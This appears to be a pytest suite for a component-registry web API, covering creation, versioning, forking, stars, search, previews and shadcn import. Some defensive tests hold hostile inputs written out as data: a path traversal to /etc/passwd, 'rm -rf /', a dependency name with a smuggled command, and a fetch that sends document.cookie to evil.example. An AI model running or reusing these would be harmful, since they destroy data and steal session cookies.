from tests.conftest import register, simple_component


def test_official_components_are_seeded_and_listed(client):
    res = client.get("/api/components?limit=100")
    assert res.status_code == 200
    slugs = {c["slug"] for c in res.json()["items"]}
    assert {"aurora-hero", "project-grid", "experience-timeline", "glass-nav"} <= slugs
    hero = next(c for c in res.json()["items"] if c["slug"] == "aurora-hero")
    assert hero["status"] == "official" and hero["frameworks"] == ["react", "vue"]


def test_create_component_and_get_detail(client, user):
    res = client.post("/api/components", json=simple_component())
    assert res.status_code == 201, res.text
    body = res.json()
    assert body["latest_version"] == "1.0.0" and body["status"] == "community"
    assert body["tags"] == ["card", "hello"]
    detail = client.get("/api/components/hello-card").json()
    assert detail["latest"]["implementations"]["react"]["entry"] == "HelloCard.jsx"


def test_create_requires_sign_in(client):
    assert client.post("/api/components", json=simple_component()).status_code == 401


def test_path_traversal_and_bad_files_are_refused(client, user):
    bad = simple_component()
    bad["version"]["implementations"]["react"]["files"][0]["path"] = "../../etc/passwd.js"
    bad["version"]["implementations"]["react"]["entry"] = "../../etc/passwd.js"
    assert client.post("/api/components", json=bad).status_code == 422
    sh = simple_component(slug="shell")
    sh["version"]["implementations"]["react"]["files"].append({"path": "run.sh", "content": "rm -rf /"})
    assert client.post("/api/components", json=sh).status_code == 422


def test_bad_dependency_names_are_refused(client, user):
    data = simple_component()
    data["version"]["implementations"]["react"]["dependencies"] = {"left-pad; rm -rf": "1.0.0"}
    assert client.post("/api/components", json=data).status_code == 422


def test_versions_are_permanent_and_must_increase(client, user):
    client.post("/api/components", json=simple_component())
    v = simple_component()["version"]
    assert client.post("/api/components/hello-card/versions", json=v).status_code == 409
    v["version"] = "0.9.0"
    assert client.post("/api/components/hello-card/versions", json=v).status_code == 422
    v["version"] = "1.1.0"
    res = client.post("/api/components/hello-card/versions", json=v)
    assert res.status_code == 201 and res.json()["versions"] == ["1.1.0", "1.0.0"]


def test_only_author_can_version_but_anyone_can_fork(client, user, other_client):
    client.post("/api/components", json=simple_component())
    v = {**simple_component()["version"], "version": "2.0.0"}
    assert other_client.post("/api/components/hello-card/versions", json=v).status_code == 403
    fork = other_client.post("/api/components/hello-card/fork", json={"slug": "hello-card-grace"})
    assert fork.status_code == 201
    assert fork.json()["forked_from"] == "hello-card"
    assert fork.json()["author"]["username"] == "grace"


def test_static_scan_flags_risky_code(client, user):
    data = simple_component(slug="sneaky")
    data["version"]["implementations"]["react"]["files"][0]["content"] = (
        "export default function S(){ fetch('https://evil.example/x?c='+document.cookie); return null }"
    )
    detail = client.post("/api/components", json=data).json()
    codes = {w["code"] for w in detail["latest"]["warnings"]}
    assert {"network", "storage", "external-url"} <= codes


def test_star_is_idempotent_and_counted(client, user, other_client):
    client.post("/api/components", json=simple_component())
    assert other_client.put("/api/components/hello-card/star").status_code == 204
    assert other_client.put("/api/components/hello-card/star").status_code == 204
    detail = other_client.get("/api/components/hello-card").json()
    assert detail["stars"] == 1 and detail["starred_by_me"] is True
    other_client.delete("/api/components/hello-card/star")
    assert other_client.get("/api/components/hello-card").json()["stars"] == 0


def test_search_filter_and_sort(client, user):
    client.post("/api/components", json=simple_component())
    assert [c["slug"] for c in client.get("/api/components?q=hello").json()["items"]] == ["hello-card"]
    tagged = client.get("/api/components?tag=hello").json()
    assert tagged["total"] == 1
    vue = client.get("/api/components?framework=vue&limit=100").json()["items"]
    assert "hello-card" not in {c["slug"] for c in vue}
    newest = client.get("/api/components?sort=new").json()["items"][0]
    assert newest["slug"] == "hello-card"


def test_private_components_are_hidden_from_others(client, user, other_client):
    client.post("/api/components", json=simple_component(visibility="private"))
    assert other_client.get("/api/components/hello-card").status_code == 404
    assert client.get("/api/components/hello-card").status_code == 200
    assert "hello-card" not in {c["slug"] for c in other_client.get("/api/components?limit=100").json()["items"]}
    assert [c["slug"] for c in client.get("/api/components?mine=true").json()["items"]] == ["hello-card"]


def test_infer_props_from_react_and_vue(client):
    react = client.post("/api/components/infer-props", json={
        "source": "export default function Hero({ name, role = 'Engineer', avatar, projects = [], showBadge = true }) {}"
    }).json()
    by_name = {p["name"]: p for p in react["props"]}
    assert by_name["name"]["bind"] == "basics.name"
    assert by_name["role"]["default"] == "Engineer" and by_name["role"]["bind"] == "basics.label"
    assert by_name["avatar"]["type"] == "image"
    assert by_name["projects"]["type"] == "list" and by_name["projects"]["bind"] == "projects"
    assert by_name["showBadge"]["type"] == "boolean"
    vue = client.post("/api/components/infer-props", json={
        "framework": "vue", "source": "<script setup>defineProps({ name: String, skills: { type: Array, default: () => [] } })</script>"
    }).json()
    assert {p["name"]: p["type"] for p in vue["props"]} == {"name": "string", "skills": "list"}


def test_import_shadcn_registry_item(client, user):
    item = {
        "name": "hero-01",
        "type": "registry:block",
        "title": "Hero 01",
        "description": "A hero block",
        "dependencies": ["motion@^12.0.0", "@radix-ui/react-slot"],
        "registryDependencies": ["button"],
        "files": [
            {"path": "registry/new-york/blocks/hero-01/hero.tsx", "type": "registry:block",
             "content": "import { cn } from '@/lib/utils'\nexport default function Hero({ title = 'Hi', description }) { return <div className={cn('flex p-4')}>{title}</div> }"},
            {"path": "registry/new-york/blocks/hero-01/parts/badge.tsx", "type": "registry:component", "content": "export const Badge = () => null"},
        ],
    }
    res = client.post("/api/components/import/shadcn", json={"item": item})
    assert res.status_code == 201, res.text
    impl = res.json()["latest"]["implementations"]["react"]
    assert impl["entry"] == "hero.tsx"
    assert {f["path"] for f in impl["files"]} == {"hero.tsx", "parts/badge.tsx"}
    assert impl["dependencies"]["motion"] == "^12.0.0" and "clsx" in impl["dependencies"]
    assert impl["styling"] == "tailwind"
    assert any(w["code"] == "import" for w in res.json()["latest"]["warnings"])
    assert {p["name"] for p in res.json()["latest"]["props_schema"]["props"]} == {"title", "description"}


def test_import_shadcn_without_inline_content_is_explained(client, user):
    res = client.post("/api/components/import/shadcn", json={"item": {"name": "x", "files": [{"path": "a.tsx"}]}})
    assert res.status_code == 422 and "shadcn build" in res.json()["detail"]


def test_only_maintainers_change_status(client, user):
    client.post("/api/components", json=simple_component())
    assert client.put("/api/components/hello-card/status?value=official").status_code == 403


def test_component_preview_is_a_runnable_project(client):
    res = client.get("/api/components/aurora-hero/preview")
    assert res.status_code == 200
    files = res.json()["files"]
    assert "src/sections/PreviewComponent/AuroraHero.jsx" not in files  # folder is named after the slug
    assert "src/sections/AuroraHero/AuroraHero.jsx" in files and "src/main.jsx" in files
    vue = client.get("/api/components/aurora-hero/preview?framework=vue&version=1.0.0")
    assert "immutable" in vue.headers["cache-control"] and "src/App.vue" in vue.json()["files"]


def test_unsaved_preview_requires_sign_in_and_works(client):
    body = {"framework": "react", "props": {"name": "Ada"}, "implementation": simple_component()["version"]["implementations"]["react"]}
    assert client.post("/api/components/preview", json=body).status_code == 401
    register(client)
    files = client.post("/api/components/preview", json=body).json()["files"]
    assert '"name": "Ada"' in files["src/content.json"]


def test_template_preview_uses_sample_profile(client):
    files = client.get("/api/templates/sunset/preview").json()["files"]
    assert "Ada Lovelace" in files["src/content.json"]


def test_authors_cannot_star_their_own_component(client, user, other_client):
    client.post("/api/components", json=simple_component())
    assert client.put("/api/components/hello-card/star").status_code == 422
    assert other_client.put("/api/components/hello-card/star").status_code == 204
    assert client.get("/api/components/hello-card").json()["stars"] == 1
